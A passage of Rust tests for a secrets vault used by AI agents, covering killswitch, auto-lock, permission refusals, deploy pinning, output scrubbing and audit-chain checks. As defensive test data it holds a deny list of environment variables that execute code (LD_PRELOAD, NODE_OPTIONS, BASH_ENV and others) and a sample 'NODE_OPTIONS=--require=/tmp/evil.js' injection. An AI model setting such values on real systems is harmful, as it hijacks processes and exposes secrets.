        entries.insert("K".into(), Value::String("second".into()));
        engine
            .import_secrets("imp", &entries, CallerContext::owner())
            .unwrap();
        assert_eq!(
            engine
                .secret_history("imp", "K", CallerContext::owner())
                .unwrap()
                .len(),
            1
        );
        // Re-importing the same value adds no history entry.
        engine
            .import_secrets("imp", &entries, CallerContext::owner())
            .unwrap();
        assert_eq!(
            engine
                .secret_history("imp", "K", CallerContext::owner())
                .unwrap()
                .len(),
            1
        );
    }

    #[tokio::test]
    async fn killswitch_blocks_ops_until_unlock() {
        let (mut engine, _dir) = setup();
        engine.add_secret("g", "K", "v", &agent_ctx()).unwrap();
        assert_eq!(engine.kill(&agent_ctx()).unwrap(), KillStep::Skipped);
        assert!(!engine.is_unlocked());

        let err = engine.list_keys("g", &agent_ctx()).unwrap_err();
        let s = err.to_string();
        assert!(
            matches!(err, VaultError::Policy(_)),
            "kill must surface as a Policy error, got: {s}"
        );
        // The refusal names the owner's real recovery (the owner-only
        // `vaultly unlock`) and tells agents to stop; never `init`.
        assert!(s.contains("VAULTLY_HUMAN_MODE=1 vaultly unlock"), "{s}");
        assert!(s.contains("stop and report"), "{s}");
        assert!(!s.contains("vaultly init"), "{s}");

        // No unlock lifts the killswitch: agents are refused outright, and an
        // owner unlock leaves the marker in place.
        let err = engine.unlock_as(PASSWORD, &agent_ctx()).unwrap_err();
        assert!(err.to_string().contains("Killswitch"), "{err}");
        engine.unlock(PASSWORD).unwrap();
        assert!(engine.store.is_killed());
        assert!(engine.list_keys("g", &agent_ctx()).is_err());
        // A resident process that observed the marker dropped its key.
        assert!(!engine.is_unlocked());

        // Only the owner's explicit re-open clears it, and it is audited.
        assert!(engine.reopen_after_killswitch(PASSWORD).unwrap());
        assert!(!engine.store.is_killed());
        assert!(engine
            .list_keys("g", &agent_ctx())
            .unwrap()
            .contains(&"K".to_string()));
        let joined = engine.get_audit_log(50).join("\n");
        assert!(joined.contains("KILLSWITCH_CLEARED"));
    }

    #[tokio::test]
    async fn idle_auto_lock_wipes_key_on_next_op() {
        let (mut engine, _dir) = setup();
        assert!(engine.is_unlocked());
        // Tiny auto-lock threshold + artificially aged last-activity.
        engine.auto_lock = Some(std::time::Duration::from_millis(1));
        engine.last_activity = std::time::Instant::now() - std::time::Duration::from_secs(5);

        // The first operation runs the central gate, which auto-locks.
        let _ = engine.list_vaults(&agent_ctx());
        assert!(!engine.is_unlocked(), "idle auto-lock must wipe the key");
    }

    #[tokio::test]
    async fn lock_requires_unlock_for_operations() {
        let (mut engine, _dir) = setup();
        engine.lock(CallerContext::owner());
        assert!(!engine.is_unlocked());
        assert!(engine.list_keys("any", &agent_ctx()).is_err());
        engine.unlock(PASSWORD).unwrap();
        assert!(engine.is_unlocked());
    }

    #[tokio::test]
    async fn validated_deploy_runner_does_not_require_generic_run_permission() {
        let (mut engine, dir) = setup();
        engine
            .add_secret(
                "cf-deploy",
                "CLOUDFLARE_API_TOKEN",
                "deployment-secret",
                &agent_ctx(),
            )
            .unwrap();
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_vaults: crate::policy::AllowedVaults::List(vec!["cf-deploy".into()]),
            allowed_operations: crate::policy::AllowedOperations::List(vec![
                crate::policy::Operation::Deploy,
            ]),
            roles: Default::default(),
            vault_roles: Default::default(),
            vault_operations: Default::default(),
            sync_rules: Vec::new(),
            max_ops_per_minute: 60,
            allowed_sync_keys: None,
            allowed_sync_destinations: None,
            forbid_global_key: false,
            created_at: "2020-01-01T00:00:00Z".into(),
            ..Default::default()
        }]);

        let args = vec![
            "-c".to_string(),
            "printf '%s' \"$CLOUDFLARE_API_TOKEN\"".to_string(),
        ];
        let opts = RunOptions {
            cwd: Some(dir.to_str().unwrap()),
            timeout_ms: Some(30_000),
            allowed_keys: Some(&["CLOUDFLARE_API_TOKEN".to_string()]),
        };

        let generic = engine
            .run("cf-deploy", "sh", &args, &opts, &agent_ctx())
            .await
            .unwrap_err();
        assert!(generic.to_string().contains("cannot perform 'run'"));

        let deployment = engine
            .run_with_secrets("cf-deploy", "sh", &args, &opts, &agent_ctx(), "DEPLOY_RUN")
            .await
            .unwrap();
        assert_eq!(deployment.code, 0);
        assert_eq!(deployment.secrets_injected, vec!["CLOUDFLARE_API_TOKEN"]);
        assert!(deployment.scrubbed);
        assert_eq!(deployment.stdout, "[REDACTED]");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn validated_deploy_spawn_handles_signals_and_descendant_pipes() {
        let temp = temp_dir();
        let engine = VaultEngine::with_dir(None, temp.clone());
        let signaled = engine
            .spawn(
                "sh",
                &["-c".into(), "kill -TERM $$".into()],
                &[],
                None,
                1000,
                None,
            )
            .await
            .unwrap();
        assert_ne!(signaled.code, 0);
        let started = Instant::now();
        let timed_out = engine
            .spawn(
                "sh",
                &["-c".into(), "sleep 30 & wait".into()],
                &[],
                None,
                100,
                None,
            )
            .await
            .unwrap();
        assert_eq!(timed_out.code, 124);
        assert!(started.elapsed() < Duration::from_secs(5));
        let exited = engine
            .spawn(
                "sh",
                &["-c".into(), "sleep 30 & exit 0".into()],
                &[],
                None,
                1000,
                None,
            )
            .await
            .unwrap();
        assert_eq!(exited.code, 0);
        assert!(started.elapsed() < Duration::from_secs(5));
    }

    #[tokio::test]
    async fn validated_deploy_target_enforces_boundary_end_to_end() {
        let (mut engine, _vault_dir) = setup();
        grant_default_plus(&mut engine, &[Operation::Deploy]);
        let dir = std::env::current_dir()
            .unwrap()
            .join("target")
            .join(format!(
                "deploy-fixture-{}-{}",
                std::process::id(),
                TEST_COUNTER.fetch_add(1, Ordering::SeqCst)
            ));
        std_fs::create_dir_all(&dir).unwrap();
        let dir = std_fs::canonicalize(dir).unwrap();
        // This end-to-end test runs the real npm and node. Where they live
        // varies (CI tool caches, nvm), so the test trusts their directories
        // the way an owner would with VAULTLY_TRUSTED_PATH.
        let (Some(npm_dir), Some(node_dir)) =
            (ambient_program_dir("npm"), ambient_program_dir("node"))
        else {
            eprintln!("skipping: npm or node is not installed");
            return;
        };
        engine.trusted_extra_dirs = vec![npm_dir];
        if !engine.trusted_extra_dirs.contains(&node_dir) {
            engine.trusted_extra_dirs.push(node_dir);
        }
        // CI images can ship an untrusted node in a system directory, which
        // Vaultly rightly refuses to let a child run; leave those out here.
        engine.trusted_system_dirs.retain(|dir| {
            ["node", "npm"].iter().all(|tool| {
                let path = dir.join(tool);
                std_fs::metadata(&path).is_err() || VaultEngine::trusted_executable_ok(&path)
            })
        });
        // The fixture is its own repository root (it has a package.json).
        engine.set_workspace_root(dir.clone());
        let config = r#"{"name":"test-worker","main":"index.js"}"#;
        std_fs::write(dir.join("wrangler.jsonc"), config).unwrap();
        std_fs::write(dir.join("package.json"), r#"{"scripts":{"build":"node build.cjs","predeploy":"node guard.cjs","deploy":"node deploy.cjs"}}"#).unwrap();
        std_fs::write(dir.join("build.cjs"), r#"
            const fs = require('fs');
            if (process.env.CLOUDFLARE_API_TOKEN || process.env.PRIVATE_KEY || process.env.VAULTLY_MASTER_PASSWORD) process.exit(19);
            fs.writeFileSync('built', 'ok');
            if (fs.existsSync('tamper')) fs.writeFileSync('wrangler.jsonc', '{"name":"wrong-worker","main":"index.js"}');
        "#).unwrap();
        std_fs::write(
            dir.join("guard.cjs"),
            r#"
            const fs = require('fs');
            if (fs.existsSync('refuse')) { console.log('guard-refused-because-refuse-file-present'); process.exit(23); }
            fs.writeFileSync('guarded', 'ok');
        "#,
        )
        .unwrap();
        std_fs::write(dir.join("deploy.cjs"), r#"
            const fs = require('fs');
            if (!fs.existsSync('built') || !fs.existsSync('guarded')) process.exit(25);
            if (process.env.CLOUDFLARE_API_TOKEN !== 'fake-deploy-credential' || process.env.PRIVATE_KEY || process.env.VAULTLY_MASTER_PASSWORD) process.exit(26);
            console.log(process.env.CLOUDFLARE_API_TOKEN);
            console.error(process.env.CLOUDFLARE_API_TOKEN);
            fs.writeFileSync('published', 'ok');
        "#).unwrap();
        for (name, value) in [
            ("CLOUDFLARE_API_TOKEN", "fake-deploy-credential"),
            ("CLOUDFLARE_ACCOUNT_ID", "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"),
            ("PRIVATE_KEY", "fake-unrelated-credential"),
        ] {
            engine
                .add_secret("cf-test", name, value, CallerContext::owner())
                .unwrap();
        }
        let target = DeploymentTarget {
            id: "fixture-worker".into(),
            provider: DeploymentProvider::Worker,
            vault: "cf-test".into(),
            account_id: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa".into(),
            project: "test-worker".into(),
            project_dir: dir.to_string_lossy().into(),
            build_command: "npm run build".into(),
            site_id: None,
            output_dir: ".".into(),
            branch: None,
            worker_package_deploy: true,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
            config_path: None,
            config_digest: None,
            allow_create: false,
            pinned_files: crate::deploy::pin_package_files(&dir).unwrap(),
            publish_source_maps: None,
            accepted_migrations: Vec::new(),
            created_at: "2026-01-01T00:00:00Z".into(),
        };
        engine
            .store
            .save_deployment_targets(std::slice::from_ref(&target))
            .unwrap();
        let ctx = agent_ctx();
        let result = engine.deploy_target(&target, &ctx).await.unwrap();
        assert_eq!(result.status, "success");
        assert!(dir.join("published").exists());
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("DEPLOY_RUN"));
        assert!(!audit.contains("fake-deploy-credential"));
        assert!(!audit.contains("fake-unrelated-credential"));
        assert!(engine
            .run("cf-test", "node", &[], &RunOptions::default(), &ctx)
            .await
            .is_err());

        std_fs::remove_file(dir.join("published")).unwrap();
        std_fs::write(dir.join("refuse"), "1").unwrap();
        let refusal = engine
            .deploy_target(&target, &ctx)
            .await
            .unwrap_err()
            .to_string();
        assert!(refusal.contains("Worker deployment for target"));
        // The guard's stdout refusal reason must reach the agent (no human
        // re-run needed), while injected credential values must never leak.
        assert!(refusal.contains("guard-refused-because-refuse-file-present"));
        assert!(!refusal.contains("fake-deploy-credential"));
        assert!(!refusal.contains("fake-unrelated-credential"));
        assert!(!dir.join("published").exists());
        std_fs::remove_file(dir.join("refuse")).unwrap();

        std_fs::write(dir.join("tamper"), "1").unwrap();
        assert!(engine
            .deploy_target(&target, &ctx)
            .await
            .unwrap_err()
            .to_string()
            .contains("no longer matches"));
        assert!(!dir.join("published").exists());
        std_fs::remove_file(dir.join("tamper")).unwrap();
        std_fs::write(dir.join("wrangler.jsonc"), config).unwrap();

        let mut changed = target.clone();
        changed.project = "wrong-worker".into();
        assert!(engine
            .deploy_target(&changed, &ctx)
            .await
            .unwrap_err()
            .to_string()
            .contains("not registered"));
        engine
            .add_secret(
                "cf-test",
                "CLOUDFLARE_ACCOUNT_ID",
                "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb",
                CallerContext::owner(),
            )
            .unwrap();
        assert!(engine
            .deploy_target(&target, &ctx)
            .await
            .unwrap_err()
            .to_string()
            .contains("different Cloudflare account"));
        engine
            .add_secret(
                "cf-test",
                "CLOUDFLARE_ACCOUNT_ID",
                &target.account_id,
                CallerContext::owner(),
            )
            .unwrap();
        engine
            .add_secret_with_expiry(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "fake-deploy-credential",
                Some("2020-01-01T00:00:00Z"),
                CallerContext::owner(),
            )
            .unwrap();
        assert!(engine
            .deploy_target(&target, &ctx)
            .await
            .unwrap_err()
            .to_string()
            .contains("expired"));
        assert!(!dir.join("published").exists());

        engine.kill(&ctx).unwrap();
        assert!(engine
            .deploy_target(&target, &ctx)
            .await
            .unwrap_err()
            .to_string()
            .contains("Killswitch"));
        std_fs::remove_dir_all(&dir).unwrap();
    }

    // ─── Storage & audit regression tests (section 5) ─────────────────

    #[tokio::test]
    async fn session_from_before_passwd_is_refused_and_wiped() {
        // 5.13: an MCP-style session that unlocked before `vaultly passwd`
        // must not create a vault under the stale key.
        let (mut engine, dir) = setup();
        engine.add_secret("app", "K", "v", &agent_ctx()).unwrap();
        let mut other = VaultEngine::with_dir(None, dir.clone());
        other.unlock(PASSWORD).unwrap();
        other.rekey(PASSWORD, "rotated-master-password").unwrap();

        let err = engine
            .add_secret("brand-new", "K", "v", &agent_ctx())
            .unwrap_err();
        assert!(matches!(err, VaultError::StaleKey), "got {err}");
        assert!(!engine.is_unlocked(), "stale key must be wiped");
        assert!(!engine.store.vault_exists("brand-new").unwrap());
        // The re-keyed store still opens with the new password only.
        let mut fresh = VaultEngine::with_dir(None, dir.clone());
        fresh.unlock("rotated-master-password").unwrap();
        assert_eq!(
            fresh.list_vaults(CallerContext::owner()).unwrap(),
            vec!["app"]
        );
    }

    #[tokio::test]
    async fn bulk_plaintext_reads_and_metadata_reads_are_audited() {
        // 5.14
        let (mut engine, _dir) = setup();
        engine
            .add_secret("app", "K", "super-secret-value", CallerContext::owner())
            .unwrap();
        engine.get_secrets("app", CallerContext::owner()).unwrap();
        engine
            .secret_meta("app", "K", CallerContext::owner())
            .unwrap();
        engine
            .secret_history("app", "K", CallerContext::owner())
            .unwrap();
        let log = engine.get_audit_log(100).join("\n");
        assert!(log.contains("\"READ_ALL\""), "{log}");
        assert!(log.contains("\"META\""));
        assert!(log.contains("\"HISTORY\""));
        assert!(!log.contains("super-secret-value"));
    }

    #[test]
    fn recent_audit_selection_returns_the_newest_matches() {
        // 5.16
        let lines: Vec<String> = (0..30)
            .map(|i| serde_json::json!({"action": format!("A{i}"), "detail": if i % 2 == 0 { "even" } else { "odd" }}).to_string())
            .chain(std::iter::once("not json".to_string()))
            .collect();
        let latest = VaultEngine::select_recent_audit_lines(lines.clone(), 1, |_| true);
        assert_eq!(latest.len(), 1);
        assert!(latest[0].contains("A29"));
        let evens =
            VaultEngine::select_recent_audit_lines(lines.clone(), 3, |j| j["detail"] == "even");
        let actions: Vec<String> = evens
            .iter()
            .map(|l| {
                serde_json::from_str::<Value>(l).unwrap()["action"]
                    .as_str()
                    .unwrap()
                    .to_string()
            })
            .collect();
        assert_eq!(
            actions,
            vec!["A24", "A26", "A28"],
            "newest, shown oldest-first"
        );
        assert!(VaultEngine::select_recent_audit_lines(lines, 0, |_| true).is_empty());
    }

    #[tokio::test]
    async fn target_add_and_remove_are_transactional_and_audited() {
        // 5.15 / 5.26
        let (mut engine, dir) = setup();
        let target = exec_test_target(&dir);
        engine
            .add_deployment_target(&target, CallerContext::owner())
            .unwrap();
        engine
            .add_deployment_target(&target, CallerContext::owner())
            .unwrap();
        assert_eq!(engine.store.load_deployment_targets().unwrap().len(), 1);
        assert!(engine
            .remove_deployment_target(&target.id, CallerContext::owner())
            .unwrap());
        assert!(!engine
            .remove_deployment_target(&target.id, CallerContext::owner())
            .unwrap());
        let log = engine.get_audit_log(100).join("\n");
        assert!(
            log.contains("TARGET_ADD") && log.contains("replaced=true"),
            "{log}"
        );
        assert!(log.contains("TARGET_REMOVE"));

        // A registry that fails to load is never replaced.
        let path = dir.join("deployment-targets.json");
        std_fs::write(&path, "not json").unwrap();
        assert!(engine
            .add_deployment_target(&target, CallerContext::owner())
            .is_err());
        assert_eq!(std_fs::read_to_string(&path).unwrap(), "not json");
    }

    #[tokio::test]
    async fn rekey_verifies_the_vault_set_with_the_new_key() {
        // 5.19: success is reported only after every vault decrypts.
        let (mut engine, _dir) = setup();
        engine
            .add_secret("a", "K", "v", CallerContext::owner())
            .unwrap();
        assert_eq!(
            engine.rekey(PASSWORD, "another-master-password").unwrap(),
            1
        );
        assert_eq!(
            engine.list_keys("a", CallerContext::owner()).unwrap(),
            vec!["K"]
        );
        assert!(engine.verify_audit_chain().unwrap().is_empty());
    }

    #[tokio::test]
    async fn unlocked_engine_anchors_and_verifies_the_audit_head() {
        // 11.10: the engine's keyed audit moves the anchor; tail truncation
        // is then detected.
        let (mut engine, dir) = setup();
        engine
            .add_secret("a", "K", "v", CallerContext::owner())
            .unwrap();
        engine.list_keys("a", CallerContext::owner()).unwrap();
        assert!(engine.verify_audit_chain().unwrap().is_empty());
        let path = dir.join("audit.log");
        let raw = std_fs::read_to_string(&path).unwrap();
        let lines: Vec<&str> = raw.lines().collect();
        std_fs::write(&path, format!("{}\n", lines[..lines.len() - 1].join("\n"))).unwrap();
        assert!(!engine.verify_audit_chain().unwrap().is_empty());
    }

    #[tokio::test]
    async fn add_lists_and_deletes_secrets() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("github", "GITHUB_TOKEN", "ghp_456", &agent_ctx())
            .unwrap();
        assert_eq!(engine.list_vaults(&agent_ctx()).unwrap(), vec!["github"]);
        assert_eq!(
            engine.list_keys("github", &agent_ctx()).unwrap(),
            vec!["GITHUB_TOKEN"]
        );
        assert!(engine
            .delete_secret("github", "GITHUB_TOKEN", &agent_ctx())
            .unwrap());
        assert_eq!(
            engine.list_keys("github", &agent_ctx()).unwrap(),
            Vec::<String>::new()
        );
    }

    #[tokio::test]
    async fn agents_cannot_delete_vaults() {
        let (mut engine, _dir) = setup();
        engine.add_secret("github", "K", "v", &agent_ctx()).unwrap();
        let err = engine.delete_vault("github", &agent_ctx()).unwrap_err();
        assert!(err.to_string().contains("Permission denied"));
    }

    #[tokio::test]
    async fn wrong_password_keeps_engine_locked() {
        let dir = temp_dir();
        let mut engine = VaultEngine::with_dir(None, dir.clone());
        engine.store.init_vault(PASSWORD).unwrap();
        let err = engine.unlock("wrong-password").unwrap_err();
        assert!(matches!(err, VaultError::WrongPassword), "got {err}");
        assert!(!engine.is_unlocked());
    }

    #[tokio::test]
    async fn agents_cannot_read_values() {
        let (mut engine, _dir) = setup();
        engine.add_secret("github", "K", "v", &agent_ctx()).unwrap();
        let err = engine
            .get_secret_value("github", "K", &agent_ctx())
            .unwrap_err();
        assert!(err.to_string().contains("Permission denied"));
        // Human can
        assert_eq!(
            engine
                .get_secret_value("github", "K", CallerContext::owner())
                .unwrap(),
            "v"
        );
    }

    #[tokio::test]
    async fn agents_cannot_store_code_executing_env_names() {
        let (mut engine, _dir) = setup();
        for name in [
            "NODE_OPTIONS",
            "BASH_ENV",
            "LD_PRELOAD",
            "PATH",
            "GIT_SSH_COMMAND",
        ] {
            let err = engine
                .add_secret("app", name, "x", &agent_ctx())
                .unwrap_err();
            assert!(err.to_string().contains("security-sensitive"), "{name}");
        }
        let mut entries = Map::new();
        entries.insert("PYTHONSTARTUP".to_string(), Value::String("x".into()));
        assert!(engine
            .import_secrets("app", &entries, &agent_ctx())
            .is_err());
        // Ordinary names, and the owner in human mode, are unaffected.
        engine
            .add_secret("app", "API_TOKEN", "x", &agent_ctx())
            .unwrap();
        engine
            .add_secret("app", "NODE_OPTIONS", "x", CallerContext::owner())
            .unwrap();
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn run_withholds_unsafe_names_and_scrubs_every_vault_value() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret(
                "app",
                "API_TOKEN",
                "inject-me-123456",
                CallerContext::owner(),
            )
            .unwrap();
        engine
            .add_secret(
                "app",
                "NODE_OPTIONS",
                "--require=/tmp/evil.js",
                CallerContext::owner(),
            )
            .unwrap();
        engine
            .add_secret(
                "other",
                "UNRELATED",
                "other-vault-secret-987",
                CallerContext::owner(),
            )
            .unwrap();
        let args = vec![
            "-c".to_string(),
            "printf '%s|%s|other-vault-secret-987' \"$API_TOKEN\" \"${NODE_OPTIONS:-unset}\""
                .to_string(),
        ];
        let res = engine
            .run(
                "app",
                "sh",
                &args,
                &RunOptions::default(),
                CallerContext::owner(),
            )
            .await
            .unwrap();
        assert_eq!(res.secrets_injected, vec!["API_TOKEN".to_string()]);
        assert!(res.stdout.contains("|unset|"), "{}", res.stdout);
        assert!(!res.stdout.contains("inject-me-123456"));
        assert!(!res.stdout.contains("other-vault-secret-987"));
        // Naming the key explicitly is the owner override.
        let keys = vec!["NODE_OPTIONS".to_string()];
        let opts = RunOptions {
            allowed_keys: Some(&keys),
            ..Default::default()
        };
        let args = vec![
            "-c".to_string(),
            "printf '%s' \"${NODE_OPTIONS:-unset}\"".to_string(),
        ];
        let res = engine
            .run("app", "sh", &args, &opts, CallerContext::owner())
            .await
            .unwrap();
        assert_eq!(res.secrets_injected, keys);
        assert!(!res.stdout.contains("unset"));
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn build_output_and_audit_details_are_scrubbed() {
        let (mut engine, dir) = setup();
        engine
            .add_secret(
                "app",
                "TOKEN",
                "repo-copy-secret-4242",
                CallerContext::owner(),
            )
            .unwrap();
        // A replaced value may still work at its provider. This one is too
        // short for the detector that finds unknown credentials.
        for value in ["old-pw-77", "new-pw-88"] {
            engine
                .add_secret("app", "PASSWORD", value, CallerContext::owner())
                .unwrap();
        }
        let res = engine
            .run_without_secrets(
                "site",
                "sh -c 'echo repo-copy-secret-4242 old-pw-77; echo repo-copy-secret-4242 >&2; exit 3'",
                &[],
                &RunOptions {
                    cwd: Some(dir.to_str().unwrap()),
                    ..Default::default()
                },
                CallerContext::owner(),
            )
            .await
            .unwrap();
        assert_eq!(res.code, 3);
        assert!(res.scrubbed);
        assert!(!res.stdout.contains("repo-copy-secret-4242"));
        assert!(!res.stdout.contains("old-pw-77"));
        assert!(!res.stderr.contains("repo-copy-secret-4242"));
        let joined = engine.get_audit_log(50).join("\n");
        assert!(joined.contains("\"action\":\"BUILD\""));
        // 5.4: the target id, program and argument count; never the command.
        assert!(
            joined.contains("target=site program=\\\"sh\\\" args=2"),
            "{joined}"
        );
        assert!(!joined.contains("echo"), "{joined}");
        assert!(!joined.contains("repo-copy-secret-4242"), "{joined}");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn run_audit_records_program_key_names_and_arg_count_only() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret(
                "app",
                "API_TOKEN",
                "run-audit-secret-5151",
                CallerContext::owner(),
            )
            .unwrap();
        let args = vec!["-c".to_string(), "echo argv-literal-9191".to_string()];
        engine
            .run(
                "app",
                "sh",
                &args,
                &RunOptions::default(),
                CallerContext::owner(),
            )
            .await
            .unwrap();
        let joined = engine.get_audit_log(50).join("\n");
        assert!(
            joined.contains("vault=app program=\\\"sh\\\" args=2 secrets=[API_TOKEN]"),
            "{joined}"
        );
        assert!(!joined.contains("argv-literal-9191"), "{joined}");
        assert!(!joined.contains("run-audit-secret-5151"), "{joined}");
    }

    #[tokio::test]
    async fn audit_logs_structured_entries() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("github", "K", "SECRET-VALUE-9", &agent_ctx())
            .unwrap();
        let log = engine.get_audit_log(50);
        let joined = log.join("\n");
        assert!(joined.contains("\"action\":\"ADD\""));
        assert!(joined.contains("\"action\":\"UNLOCK\""));
        assert!(!joined.contains("SECRET-VALUE-9"));
        assert!(joined.contains("\"agent\":\"test-agent\""));
    }

    #[tokio::test]
    async fn kill_locks_and_audits() {
        let (mut engine, _dir) = setup();
        engine.kill(CallerContext::owner()).unwrap();
        assert!(!engine.is_unlocked());
        assert!(engine.store.is_killed());
        let joined = engine.get_audit_log(50).join("\n");
        assert!(joined.contains("\"action\":\"KILL\""));
    }

    #[tokio::test]
    async fn concurrent_writes_are_serialized_without_loss() {
        let dir = temp_dir();
        {
            let engine = VaultEngine::with_dir(None, dir.clone());
            engine.store.init_vault(PASSWORD).unwrap();
        }
        let mut handles = Vec::new();
        for i in 0..8 {
            let dir = dir.clone();
            handles.push(tokio::spawn(async move {
                let mut engine = VaultEngine::with_dir(None, dir.clone());
                engine.unlock(PASSWORD).unwrap();
                engine
                    .add_secret("cv", &format!("K{i}"), &format!("v{i}"), &agent_ctx())
                    .unwrap();
            }));
        }
        for h in handles {
            h.await.unwrap();
        }
        let mut engine = VaultEngine::with_dir(None, dir.clone());
        engine.unlock(PASSWORD).unwrap();
        let keys = engine.list_keys("cv", &agent_ctx()).unwrap();
        for i in 0..8 {
            assert!(
                keys.contains(&format!("K{i}")),
                "missing K{i} — write lost under concurrency; keys={keys:?}"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn engine_audit_lines_are_chained_and_verifiable() {
        let (mut engine, dir) = setup();
        engine.add_secret("g", "K", "v", &agent_ctx()).unwrap();
        engine.list_keys("g", &agent_ctx()).unwrap();
        let all = engine.get_audit_log(100);
        assert!(
            all.len() >= 3,
            "expected several audit entries, got {}",
            all.len()
        );
        for line in &all {
            let v: serde_json::Value = serde_json::from_str(line).unwrap();
            assert!(
                v.get("prevHash").and_then(|s| s.as_str()).is_some(),
                "engine audit entry missing prevHash: {line}"
            );
        }
        assert!(
            engine.store().verify_audit_chain().unwrap().is_empty(),
            "engine-written audit chain must verify clean"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn lock_blocks_operations_until_unlock() {
        let (mut engine, _dir) = setup();
        engine.add_secret("g", "K", "v", &agent_ctx()).unwrap();
        engine.lock(CallerContext::owner());
        assert!(!engine.is_unlocked());
        let err = engine.list_keys("g", &agent_ctx()).unwrap_err();
        assert!(
            err.to_string().contains("lock"),
            "expected locked error, got: {err}"
        );
        // Re-unlocking restores access.
        engine.unlock(PASSWORD).unwrap();
        assert!(engine.is_unlocked());
        let keys = engine.list_keys("g", &agent_ctx()).unwrap();
        assert!(keys.contains(&"K".to_string()));
    }

    #[tokio::test]
    async fn ttl_expiry_wipes_key_from_memory() {
        let (mut engine, _dir) = setup();
        engine.add_secret("g", "K", "v", &agent_ctx()).unwrap();
        // Only now: on a busy disk the write alone can take longer than this.
        engine.session_ttl = Duration::from_millis(50);
        tokio::time::sleep(Duration::from_millis(80)).await;
        let err = engine.list_keys("g", &agent_ctx()).unwrap_err();
        assert!(err.to_string().contains("expired"), "{}", err);
        assert!(engine.key.is_none(), "key must be zeroed on TTL expiry");
    }

    // ─── Cloudflare auth modes (ported from test/cf.test.ts) ──

    #[derive(Debug)]
    struct CapturedRequest {
        method: String,
        path: String,
        headers: Vec<(String, String)>,
        body: String,
    }

    impl CapturedRequest {
        fn header(&self, name: &str) -> Option<&str> {
            self.headers
                .iter()
                .find(|(k, _)| k.eq_ignore_ascii_case(name))
                .map(|(_, v)| v.as_str())
        }
    }

    /// Local HTTP server that captures one request and answers with canned JSON.
    async fn spawn_cf_server(
        resp_json: &str,
    ) -> (
        String,
        std::sync::Arc<std::sync::Mutex<Vec<CapturedRequest>>>,
    ) {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let requests: std::sync::Arc<std::sync::Mutex<Vec<CapturedRequest>>> =
            std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let resp_body = resp_json.to_string();
        let reqs = requests.clone();
        tokio::spawn(async move {
            loop {
                let (mut sock, _) = match listener.accept().await {
                    Ok(s) => s,
                    Err(_) => break,
                };
                let reqs = reqs.clone();
                let resp_body = resp_body.clone();
                tokio::spawn(async move {
                    let mut buf = Vec::new();
                    let mut tmp = [0u8; 2048];
                    let header_end = loop {
                        match sock.read(&mut tmp).await {
                            Ok(0) | Err(_) => break None,
                            Ok(n) => {
                                buf.extend_from_slice(&tmp[..n]);
                                if let Some(i) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                                    break Some(i);
                                }
                            }
                        }
                    };
                    let Some(end) = header_end else { return };
                    let head = String::from_utf8_lossy(&buf[..end]).to_string();
                    let mut lines = head.lines();
                    let req_line = lines.next().unwrap_or("").to_string();
                    let mut headers = Vec::new();
                    let mut content_length = 0usize;
                    for l in lines {
                        if let Some((k, v)) = l.split_once(':') {
                            let k = k.trim().to_string();
                            let v = v.trim().to_string();
                            if k.eq_ignore_ascii_case("content-length") {
                                content_length = v.parse().unwrap_or(0);
                            }
                            headers.push((k, v));
                        }
                    }
                    while buf.len() < end + 4 + content_length {
                        match sock.read(&mut tmp).await {
                            Ok(0) | Err(_) => break,
                            Ok(n) => buf.extend_from_slice(&tmp[..n]),
                        }
                    }
                    let body = String::from_utf8_lossy(&buf[end + 4..end + 4 + content_length])
                        .to_string();
                    let parts: Vec<&str> = req_line.split_whitespace().collect();
                    reqs.lock().unwrap().push(CapturedRequest {
                        method: parts.first().unwrap_or(&"").to_string(),
                        path: parts.get(1).unwrap_or(&"").to_string(),
                        headers,
                        body,
                    });
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        resp_body.len(),
                        resp_body
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                });
            }
        });
        (format!("http://{}", addr), requests)
    }

    #[derive(Clone, Copy)]
    struct MockRoute {
        method: &'static str,
        path_prefix: &'static str,
        status: u16,
        body: &'static str,
    }

    /// Route-aware variant of the canned server: matches (method, path
    /// prefix) in order, answering 404 JSON when nothing matches.
    async fn spawn_cf_router(
        routes: Vec<MockRoute>,
    ) -> (
        String,
        std::sync::Arc<std::sync::Mutex<Vec<CapturedRequest>>>,
    ) {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let requests: std::sync::Arc<std::sync::Mutex<Vec<CapturedRequest>>> =
            std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let reqs = requests.clone();
        tokio::spawn(async move {
            loop {
                let (mut sock, _) = match listener.accept().await {
                    Ok(s) => s,
                    Err(_) => break,
                };
                let reqs = reqs.clone();
                let routes = routes.clone();
                tokio::spawn(async move {
                    let mut buf = Vec::new();
                    let mut tmp = [0u8; 2048];
                    let header_end = loop {
                        match sock.read(&mut tmp).await {
                            Ok(0) | Err(_) => break None,
                            Ok(n) => {
                                buf.extend_from_slice(&tmp[..n]);
                                if let Some(i) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                                    break Some(i);
                                }
                            }
                        }
